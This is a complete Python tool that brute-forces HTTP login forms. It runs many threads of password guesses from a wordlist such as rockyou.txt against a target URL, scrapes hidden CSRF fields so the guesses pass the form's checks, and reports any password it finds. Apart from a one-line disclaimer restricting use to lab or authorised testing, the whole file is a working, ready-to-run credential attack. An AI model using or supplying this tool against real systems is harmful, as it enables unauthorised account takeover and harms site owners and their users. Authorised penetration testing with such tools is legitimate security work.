#!/usr/bin/env python3
"""
Login Brute Forcer
==================
Attempts to brute-force login forms using a wordlist.
Supports HTTP form-based login pages.

Usage:
    python bruteforcer.py -u http://target.com/login -w wordlist.txt
    python bruteforcer.py -u http://target.com/login -w wordlist.txt --username admin
    python bruteforcer.py -u http://target.com/login -w wordlist.txt --threads 20

Requirements:
    pip install requests bs4
    Download wordlists from: /usr/share/wordlists/ (Kali Linux)
    Common wordlist: rockyou.txt

⚠️  FOR EDUCATIONAL USE IN LAB ENVIRONMENTS ONLY
    Only test on systems you own or have explicit written permission to test.
"""

import requests
from bs4 import BeautifulSoup
import argparse
import threading
from queue import Queue
import sys
import time


def get_arguments():
    parser = argparse.ArgumentParser(description="HTTP Login Brute Forcer")
    parser.add_argument("-u", "--url",      dest="url",       required=True,
                        help="Target login URL")
    parser.add_argument("-w", "--wordlist", dest="wordlist",  required=True,
                        help="Path to password wordlist file")
    parser.add_argument("--username",       dest="username",  default="admin",
                        help="Username to test (default: admin)")
    parser.add_argument("--user-field",     dest="user_field",default="username",
                        help="Username field name in form (default: username)")
    parser.add_argument("--pass-field",     dest="pass_field",default="password",
                        help="Password field name in form (default: password)")
    parser.add_argument("--fail-text",      dest="fail_text", default="invalid",
                        help="Text that appears on failed login (default: 'invalid')")
    parser.add_argument("-t", "--threads",  dest="threads",   type=int, default=10,
                        help="Number of threads (default: 10)")
    return parser.parse_args()


def load_wordlist(path):
    """Load passwords from a wordlist file."""
    try:
        with open(path, "r", errors="ignore") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Wordlist not found: {path}")
        sys.exit(1)


def get_hidden_fields(url):
    """
    Some login forms have hidden CSRF tokens.
    Fetch the login page and extract hidden input values.
    """
    try:
        response = requests.get(url, timeout=10)
        soup = BeautifulSoup(response.content, "html.parser")
        hidden = {}
        for tag in soup.find_all("input", type="hidden"):
            name  = tag.get("name")
            value = tag.get("value", "")
            if name:
                hidden[name] = value
        return hidden, response.cookies
    except Exception:
        return {}, None


def try_login(url, username, password, user_field, pass_field, fail_text,
              hidden_fields, cookies, found_event, results, lock):
    """Attempt a single login. Sets found_event if successful."""
    if found_event.is_set():
        return

    data = {user_field: username, pass_field: password}
    data.update(hidden_fields)  # include CSRF tokens etc.

    try:
        response = requests.post(
            url, data=data, cookies=cookies,
            timeout=10, allow_redirects=True
        )

        # If fail_text is NOT in response → login succeeded
        if fail_text.lower() not in response.text.lower():
            with lock:
                if not found_event.is_set():
                    found_event.set()
                    results["password"] = password
                    print(f"\n{'!'*55}")
                    print(f"[+] PASSWORD FOUND!")
                    print(f"    Username: {username}")
                    print(f"    Password: {password}")
                    print(f"{'!'*55}\n")

    except requests.RequestException:
        pass


def brute_force(url, username, passwords, user_field, pass_field,
                fail_text, thread_count):
    """Multi-threaded brute force attack."""

    # Get hidden fields and session cookies from the login page
    hidden_fields, cookies = get_hidden_fields(url)
    if hidden_fields:
        print(f"[*] Found hidden fields: {list(hidden_fields.keys())}")

    found_event = threading.Event()
    results     = {}
    lock        = threading.Lock()
    queue       = Queue()

    for pwd in passwords:
        queue.put(pwd)

    total = len(passwords)
    attempted = [0]

    def worker():
        while not queue.empty() and not found_event.is_set():
            password = queue.get()
            try_login(url, username, password, user_field, pass_field,
                      fail_text, hidden_fields, cookies, found_event, results, lock)
            with lock:
                attempted[0] += 1
                if attempted[0] % 50 == 0:
                    pct = round((attempted[0] / total) * 100, 1)
                    print(f"\r[*] Tried: {attempted[0]}/{total} ({pct}%)", end="")
            queue.task_done()

    threads = []
    for _ in range(thread_count):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    return results


def main():
    args = get_arguments()

    print(f"\n{'='*55}")
    print(f"  Login Brute Forcer")
    print(f"{'='*55}")
    print(f"  Target:    {args.url}")
    print(f"  Username:  {args.username}")
    print(f"  Wordlist:  {args.wordlist}")
    print(f"  Threads:   {args.threads}")
    print(f"  Fail text: '{args.fail_text}'")
    print(f"{'='*55}\n")

    passwords = load_wordlist(args.wordlist)
    print(f"[*] Loaded {len(passwords)} passwords from wordlist")
    print(f"[*] Starting brute force...\n")

    start = time.time()
    results = brute_force(
        args.url, args.username, passwords,
        args.user_field, args.pass_field,
        args.fail_text, args.threads
    )
    elapsed = round(time.time() - start, 2)

    if not results:
        print(f"\n\n[!] Password not found in wordlist ({len(passwords)} attempts in {elapsed}s)")
        print("[*] Try a larger wordlist (e.g. rockyou.txt)")
    else:
        print(f"\n[*] Completed in {elapsed}s")


if __name__ == "__main__":
    main()
